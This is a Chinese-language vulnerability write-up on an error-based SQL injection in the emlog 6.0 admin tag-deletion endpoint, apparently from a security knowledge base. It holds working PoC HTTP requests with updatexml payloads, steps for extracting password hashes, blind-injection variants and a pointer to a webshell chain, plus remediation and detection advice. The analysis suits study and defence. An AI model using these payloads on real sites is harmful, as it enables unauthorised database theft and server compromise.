---
id: web-generic-sqli-emlog-admin-tag-delete-numeric-array-key
title: emlog 6.0 后台 tag.php 删除标签：tag 数组下标未过滤先拼 getBlogIdsFromTagId 的 SELECT tid，updatexml 报错注入（DELETE 同样可注入）
type: scenario
domain: web
path: web/generic/sqli
technique: emlog-admin-tag-delete-array-key-numeric-sqli
tags:
- sqli
- php
- mysql
- emlog
- cms
- updatexml
- error-based
- delete
- backend
- array-key
cve: []
severity: high
confidence: high
affected_versions: emlog 6.0
status: verified
created: '2026-11-22'
updated: '2026-12-09'
verification:
  verified_by: verifier-V1010
  verified_at: '2026-12-09T22:06:03+08:00'
  notes: 复核修复：sink 已按图03/05改为 getBlogIdsFromTagId 最先执行的 SELECT gid FROM emlog_tag where tid=$tagId（实测 updatexml 报错在此），后续 DELETE 同样可注入也已在原理/边界保留；tag 数组下标注入、token、updatexml 回显 root@localhost 与原文一致；本次为静态核对未复跑 PoC。
url: /docs/web/generic/sqli/web-generic-sqli-emlog-admin-tag-delete-numeric-array-key/
draft: false
kb_aliases:
- emlog 后台注入一
- deleteTag 注入
- dell_all_tag 注入
- tag 数组下标注入
- tid 未加引号注入
---

## 一句话结论

emlog 6.0 后台删除标签时，`/admin/tag.php?action=dell_all_tag` 把 POST `tag` 数组的下标原样传给 `deleteTag($tagId)`；`deleteTag` 首先调用 `getBlogIdsFromTagId($tagId)` 执行 `SELECT 'gid' FROM emlog_tag where tid=$tagId`（截图实测），`$tagId` 无引号无 intval 直接拼在数字上下文，把注入语句写进数组下标即可在此 SELECT 处注入，借助 `query()` 的报错回显用 `updatexml` 读数据；后续的 DELETE 同样可注入。

## 原理

- 入口逻辑（`admin/tag.php`）：删除选中标签时调用 `deleteTag` 函数，`$tagId` 来自请求参数 `tag` 数组的下标（`tag[2]=1` 中的 `2`），而不是数组值。系统「在外部传入 post 值时并没有做全局过滤」，下标未经 `intval` 就进入模型层。
- Sink（模型层 `deleteTag`）：
  ```php
  function deleteTag($tagId) {
      $linked_blogs = $this->getBlogIdsFromTagId($tagId);
      foreach ($linked_blogs as $blogId) {
          $this->removeTagIdFromBlog($blogId, $tagId);
      }
      $this->db->query("DELETE FROM ".DB_PREFIX."tag where tid=$tagId");
  }
  ```
  `$tagId` 处于 `tid=` 之后的数字上下文，既没有单引号包裹也没有强制整型；因此不需要闭合引号，直接追加 `and updatexml(...)#` 即可改写 SQL。
- **最先执行的 sink 是 SELECT**：`getBlogIdsFromTagId($tagId)` 在 DELETE 之前先执行 `query("SELECT 'gid' FROM ".DB_PREFIX."tag where tid=$tagId")`，实测的 updatexml 报错正是出现在这条 SELECT 上；`$tagId` 在 `tid=` 后同样是数字上下文。
- 为什么能回显：`query()` 执行失败时框架把数据库错误信息输出到页面（原文截图响应中直接出现了 `XPATH syntax error: 'root@localhost'`），构成报错注入。
- 危害：后台会话持有者可读任意库表（管理员/用户口令哈希、配置等），若数据库账号带 `FILE` 权限还可尝试写文件；后台注入本身也意味着「后台管理员」与「数据库管理员」权限边界被打穿。

## 触发条件

- 目标为 emlog 6.0（原文审计版本）。
- 攻击者持有有效后台会话（标签管理为后台功能），且请求携带页面签发的 CSRF token（`token` 参数）。
- MySQL 数据库，`getBlogIdsFromTagId` 的 `SELECT ... where tid=$tagId`（以及后续 DELETE）拼接形态未修复。
- 页面会回显 SQL 错误（报错注入前提）；不回显时可改布尔/时间盲注。

## 利用步骤

1. 登录后台进入「标签」管理，勾选任意标签点删除，抓包得到 `POST /admin/tag.php?action=dell_all_tag`，请求体形如 `tag[2]=1&token=<页面 token>`，确认下标 `2` 被当作 `$tagId`。
2. 把下标改成注入表达式：`tag[2 and updatexml(0x3a,concat(1,(select user())),1)#]=1&token=<token>`。
3. 服务端先执行 `SELECT 'gid' FROM emlog_tag where tid=2 and updatexml(0x3a,concat(1,(select user())),1)#`（deleteTag 开头调用的 getBlogIdsFromTagId，实测报错即发生在这条 SELECT；后续 DELETE 也会带上同一 payload），`#` 注释掉余下 SQL；页面返回 `XPATH syntax error: 'root@localhost'` 即注入成功。
4. 替换 `select user()` 为 `select database()`、`select password from emlog_user limit 1` 等逐项拖库；`0x3a` 为冒号分隔符，结果长度受报错回显长度限制时可配合 `substr`。
5. 若回显被关闭，改用 `sleep()` 时间盲注或布尔条件。

## PoC

```http
POST /admin/tag.php?action=dell_all_tag HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded
Cookie: <emlog 管理员会话>

tag[2]=1&token=<页面 token>
```

确认下标参与 SQL 后注入：

```http
POST /admin/tag.php?action=dell_all_tag HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded
Cookie: <emlog 管理员会话>

tag[2 and updatexml(0x3a,concat(1,(select user())),1)#]=1&token=<页面 token>
```

响应中回显：

```text
SQL语句执行错误：SELECT 'gid' FROM emlog_tag where tid=2 and updatexml(0x3a,concat(1,(select user())),1)#
XPATH syntax error: 'root@localhost'
```

## 变体与关联

- 变体：`tag[<payload>]=1` 的下标位置可换用任意数字上下文 payload（`and if(...,sleep(2),0)`、`and (select ... )`）；`#` 在部分编码场景可换 `-- -`。
- 关联：[[web-generic-sqli-emlog-admin-widgets-option-value-serialize-breakout]]（同文章另一处后台注入，widgets.php 序列化单引号闭合）；[[web-generic-sqli-emlog-admin-getusers-like-concat]]（同产品 user.php 搜索 LIKE 注入，需注意短路差异）；[[web-generic-file-upload-emlog-admin-plugin-zip-same-name-php-webshell]]（拿到会话后的 getshell 组合）。
- 边界：删除标签前 `getBlogIdsFromTagId` 会先执行 SELECT tid（最先触发的 sink，实测报错发生在这里），后续的 `removeTagIdFromBlog`/DELETE 同样接收同一 `$tagId`；原文截图演示的是 SELECT 处的报错回显。

## 检测与防御

- 根治：`deleteTag` 及同类模型方法对 `$tagId` 强制 `intval`，或用预处理/参数化查询；数组下标只允许纯数字。
- 加固：后台所有写操作参数统一整型化；`query()` 捕获异常时不把数据库错误输出到页面；数据库账号最小权限（去掉 FILE）。
- 检测：`/admin/tag.php?action=dell_all_tag` 请求中出现 `updatexml`、`extractvalue`、`sleep`、`select`、`#` 等特征，或数组下标不是数字；Web 日志中该接口的 200 响应后紧跟数据库报错页面。
